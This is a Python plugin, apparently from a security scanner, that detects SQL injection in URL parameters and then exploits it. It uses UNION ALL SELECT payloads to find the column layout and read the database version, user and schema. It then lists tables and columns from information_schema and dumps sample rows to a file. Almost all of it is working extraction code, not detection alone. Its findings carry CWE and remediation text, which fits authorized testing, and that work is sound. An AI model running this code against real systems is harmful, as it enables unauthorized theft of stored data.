"""SQL injection, carried through to the data.

The value is replaced before injecting. Keeping the original one leaves the real
row on the page, and that row hides the UNION row; a negative number matches
nothing, so only the injected row renders. The baseline is therefore the same
page with the replacement value and no quote, not the untouched page.

Responses are compared by content similarity, never by byte length. A quote must
move the page away from that baseline and a comment must bring it back.

Every expression that carries its own FROM is wrapped in parentheses, because
FROM belongs to the SELECT and not to CONCAT. Each read is traced with its length
so an empty result can be told apart from an unreachable one.

Every exit writes a trace to sqli-break.txt.
"""

from __future__ import annotations

import re
from difflib import SequenceMatcher
from pathlib import Path
from urllib.parse import parse_qsl, quote, urlencode, urlsplit, urlunsplit

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity

MAX_ENDPOINTS = 4
MAX_PARAMS = 10
MAX_COLUMNS = 30
MAX_TABLES = 12
MAX_ROWS = 5

COMMENTS = ("-- -", "#", "/* - */")
FILLERS = ("-9603", "0")

MOVED = 0.90
SAME = 0.97

MARKERS = (
    "you have an error in your sql syntax",
    "sql syntax",
    "warning: mysql",
    "mysqli_sql_exception",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "syntax error at or near",
    "pg_query(",
    "sqlite3.operationalerror",
    "sqlstate[",
    "ora-0",
    "unknown column",
)
SPACE = " "
SEP = "~"
FLAG = "ABC"


def _marker(text: str) -> str:
    low = text.lower()
    for marker in MARKERS:
        if marker in low:
            return marker
    return ""


def _norm(res) -> str:
    text = getattr(res, "text", "") or ""
    return " ".join(text.split())


def _ratio(first, second) -> float:
    left, right = _norm(first), _norm(second)
    if not left and not right:
        return 1.0
    return SequenceMatcher(None, left, right).quick_ratio()


def _size(res) -> int:
    body = getattr(res, "body", None)
    if body:
        return len(body)
    return len(getattr(res, "text", "") or "")


def _changed(base, other) -> bool:
    if other.status != base.status:
        return True
    return _ratio(base, other) < MOVED


def _restored(base, other) -> bool:
    if other.status != base.status:
        return False
    return _ratio(base, other) >= SAME


def _rebuild(url: str, name: str, value: str) -> str:
    parts = urlsplit(url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    rebuilt = [(key, value if key == name else old) for key, old in pairs]
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(rebuilt, quote_via=quote), ""))


def _value(url: str, name: str) -> str:
    for key, value in parse_qsl(urlsplit(url).query, keep_blank_values=True):
        if key == name:
            return value
    return ""


def _extract(text: str):
    found = re.findall(re.escape(SEP) + "([^" + re.escape(SEP) + "]*)" + re.escape(SEP), text)
    return [item.strip() for item in found if item.strip()]


def _artifact(ctx: PocContext, name: str, text: str) -> None:
    for attr in ("write_artifact", "artifact", "save_artifact"):
        method = getattr(ctx, attr, None)
        if callable(method):
            try:
                method(name, text)
                return
            except Exception:
                continue
    try:
        folder = Path("poc_out")
        folder.mkdir(parents=True, exist_ok=True)
        (folder / name).write_text(text, "utf-8")
    except OSError:
        pass


class SqliDump(PocPlugin):
    id = "poc.sqli_dump"
    name = "SQL injection (extraction)"
    description = "Confirms the break, then reads version, schema, tables and rows."
    version = "1.8.0"
    order = 42
    needs = ("crawl",)

    def run(self, ctx: PocContext) -> None:
        targets = [item.url for item in ctx.endpoints() if item.params]
        own = ctx.config.get("url")
        if isinstance(own, str) and own and own not in targets:
            targets.insert(0, own)

        diag = []
        for url in targets[:MAX_ENDPOINTS]:
            found = self._break(ctx, url, diag)
            if found is None:
                continue
            name, quote_char, ref, mode, comment, value = found
            try:
                self._exploit(ctx, url, name, quote_char, ref, mode, comment,
                              value, diag)
            finally:
                _artifact(ctx, "sqli-break.txt", "\n".join(diag))
            return

        _artifact(ctx, "sqli-break.txt", "\n".join(diag) or "no candidate")
        ctx.emit(
            title="No injectable parameter found by extraction",
            severity=Severity.INFO, status=Status.OBSERVED, confidence="low",
            category="poc.sqli", url=str(own or ""), method="GET",
            evidence="\n".join(diag[:40]),
            description="Every parameter of every candidate endpoint was tried "
                        "with a replacement value and an opening quote, and none "
                        "moved the page in a reversible way.",
            impact="Nothing to extract on these endpoints.",
            remediation="Add a parameter or a login if the surface is behind one.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "extraction"])

    # -- discovery ------------------------------------------------------- #

    def _break(self, ctx: PocContext, url: str, diag: list):
        names = [k for k, _ in parse_qsl(urlsplit(url).query,
                                        keep_blank_values=True)][:MAX_PARAMS]
        for name in names:
            original = _value(url, name)
            for value in FILLERS + (original,):
                ref = ctx.http.get(_rebuild(url, name, value))
                if ref is None or ref.blocked or ref.error or ref.status >= 400:
                    diag.append(name + "=" + value + " ref unusable")
                    continue

                for quote_char in ("'", '"', ""):
                    broken = ctx.http.get(_rebuild(url, name, value + quote_char))
                    if broken is None or broken.blocked or broken.error:
                        continue

                    moved = _ratio(ref, broken)
                    mode = ""
                    if _marker(broken.text):
                        mode = "error"
                    elif moved < MOVED:
                        mode = "delta"
                    if not mode:
                        diag.append(name + "=" + value + quote_char + " ratio="
                                    + format(moved, ".3f") + " no-change")
                        continue

                    for comment in COMMENTS:
                        healed = ctx.http.get(
                            _rebuild(url, name, value + quote_char + comment))
                        if healed is None or healed.error or healed.blocked:
                            continue
                        back = _ratio(ref, healed)
                        if back >= SAME:
                            diag.append(name + "=" + value + quote_char
                                        + " mode=" + mode + " comment="
                                        + repr(comment) + " back="
                                        + format(back, ".3f") + " MATCH")
                            return name, quote_char, ref, mode, comment, value
                        if mode == "error" and not _marker(healed.text):
                            diag.append(name + "=" + value + quote_char
                                        + " mode=" + mode + " comment="
                                        + repr(comment) + " marker-gone MATCH")
                            return name, quote_char, ref, mode, comment, value
                    diag.append(name + "=" + value + quote_char + " mode=" + mode
                                + " no comment healed")
        return None

    # -- extraction ------------------------------------------------------ #

    def _union(self, url: str, name: str, value: str, quote_char: str,
               select: str, comment: str) -> str:
        payload = (f"{value}{quote_char}{SPACE}UNION{SPACE}ALL{SPACE}"
                   f"SELECT{SPACE}{select}{comment}")
        return _rebuild(url, name, payload)

    def _columns(self, ctx: PocContext, url: str, name: str, value: str,
                 quote_char: str, comment: str, diag: list) -> int:
        cell = (f"CONCAT(0x{SEP.encode().hex()},0x{FLAG.encode().hex()},"
                f"0x{SEP.encode().hex()})")
        for count in range(1, MAX_COLUMNS + 1):
            cells = [cell] * count
            probe = ctx.http.get(self._union(url, name, value, quote_char,
                                             ",".join(cells), comment))
            if probe is None or probe.error or probe.blocked:
                continue
            if SEP + FLAG + SEP in probe.text:
                diag.append("width " + str(count) + " by marker")
                return count
        diag.append("width unknown")
        return 0

    def _text_column(self, ctx: PocContext, url: str, name: str, value: str,
                     quote_char: str, width: int, comment: str) -> int:
        cell = (f"CONCAT(0x{SEP.encode().hex()},0x{FLAG.encode().hex()},"
                f"0x{SEP.encode().hex()})")
        for index in range(width):
            cells = ["NULL"] * width
            cells[index] = cell
            probe = ctx.http.get(self._union(url, name, value, quote_char,
                                             ",".join(cells), comment))
            if probe is None or probe.error or probe.blocked:
                continue
            if SEP + FLAG + SEP in probe.text:
                return index
        return -1

    def _read(self, ctx: PocContext, url: str, name: str, value: str,
              quote_char: str, width: int, index: int, expression: str,
              comment: str) -> str:
        cells = ["NULL"] * width
        cells[index] = (f"CONCAT(0x{SEP.encode().hex()},{expression},"
                        f"0x{SEP.encode().hex()})")
        probe = ctx.http.get(self._union(url, name, value, quote_char,
                                         ",".join(cells), comment))
        if probe is None or probe.error or probe.blocked:
            return ""
        values = _extract(probe.text)
        return values[0] if values else ""

    def _exploit(self, ctx: PocContext, url: str, name: str, quote_char: str,
                 ref, mode: str, comment: str, value: str, diag: list) -> None:
        width = self._columns(ctx, url, name, value, quote_char, comment, diag)
        if not width:
            ctx.emit(
                title=f"SQL injection in '{name}' but column count failed",
                severity=Severity.HIGH, status=Status.LIKELY, confidence="medium",
                category="poc.sqli", url=url, method="GET",
                evidence=ctx.evidence_block(ref, ref) + "\n\n=== trace ===\n"
                         + "\n".join(diag),
                description=f"Parameter '{name}' breaks with a quote ({mode} "
                            f"signal) but no column count could be established.",
                impact="The parameter reaches the query; extraction needs a "
                       "manual column count.",
                remediation="Use prepared statements.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", name])
            return

        index = self._text_column(ctx, url, name, value, quote_char, width,
                                  comment)
        diag.append("width " + str(width) + " text-col " + str(index))
        if index < 0:
            ctx.emit(
                title=f"SQL injection in '{name}', UNION renders but no text column",
                severity=Severity.HIGH, status=Status.LIKELY, confidence="medium",
                category="poc.sqli", url=url, method="GET",
                evidence=ctx.evidence_block(ref, ref) + "\n\n=== trace ===\n"
                         + "\n".join(diag),
                description=f"Parameter '{name}' breaks and a UNION with {width} "
                            f"columns renders, but none of them returns text.",
                impact="The parameter reaches the query; the readable column "
                       "still has to be located.",
                remediation="Use prepared statements.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", name])
            return

        def read(expression: str) -> str:
            got = self._read(ctx, url, name, value, quote_char, width, index,
                             expression, comment)
            diag.append("read " + expression[:44] + " -> " + str(len(got)))
            return got

        version = read("@@version") or read("VERSION()")
        schema = read("DATABASE()")
        user = read("USER()") or read("CURRENT_USER()")
        tables_raw = read(
            "(SELECT GROUP_CONCAT(TABLE_NAME SEPARATOR 0x2c) FROM "
            "information_schema.TABLES WHERE TABLE_SCHEMA=DATABASE())")
        tables = [item for item in tables_raw.split(",") if item.strip()][:MAX_TABLES]

        report = [f"parameter : {name}", f"filler    : {value}",
                  f"quote     : {quote_char or 'none'}", f"comment   : {comment}",
                  f"signal    : {mode}", f"columns   : {width}",
                  f"text col  : {index}", f"version   : {version}",
                  f"database  : {schema}", f"user      : {user}",
                  f"tables    : {', '.join(tables)}", ""]

        for table in tables[:3]:
            columns_raw = read(
                "(SELECT GROUP_CONCAT(COLUMN_NAME SEPARATOR 0x2c) FROM "
                "information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() "
                f"AND TABLE_NAME=0x{table.encode().hex()})")
            columns = [item for item in columns_raw.split(",") if item.strip()]
            report.append(f"[{table}] {', '.join(columns)}")
            if not columns:
                continue
            picked = columns[:4]
            for offset in range(MAX_ROWS):
                row = read(
                    "(SELECT CONCAT_WS(0x7c," + ",".join(picked) + ") FROM "
                    f"`{table}` LIMIT {offset},1)")
                if not row:
                    break
                report.append(f"  {row}")
            report.append("")

        body = "\n".join(report)
        _artifact(ctx, "sqli-dump.txt", body)

        ctx.emit(
            title=f"SQL injection in '{name}' extracts database content",
            severity=Severity.CRITICAL, status=Status.CONFIRMED, confidence="high",
            category="poc.sqli",
            url=self._union(url, name, value, quote_char, "NULL" * width,
                            comment),
            method="GET",
            evidence=ctx.evidence_block(ref, ref) + "\n\n=== extraction ===\n" + body,
            description=f"Parameter '{name}' is concatenated into the query. "
                        f"A UNION ALL with {width} column(s) renders, and column "
                        f"{index} returns text, so the result set is readable.",
            impact=f"Backend {version or 'database'} as {user or 'the app user'}, "
                   f"schema {schema or '?'}, {len(tables)} table(s) listed.",
            remediation="Use prepared statements for every parameter and drop "
                        "the driver error output from production responses.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "union", "extraction"])
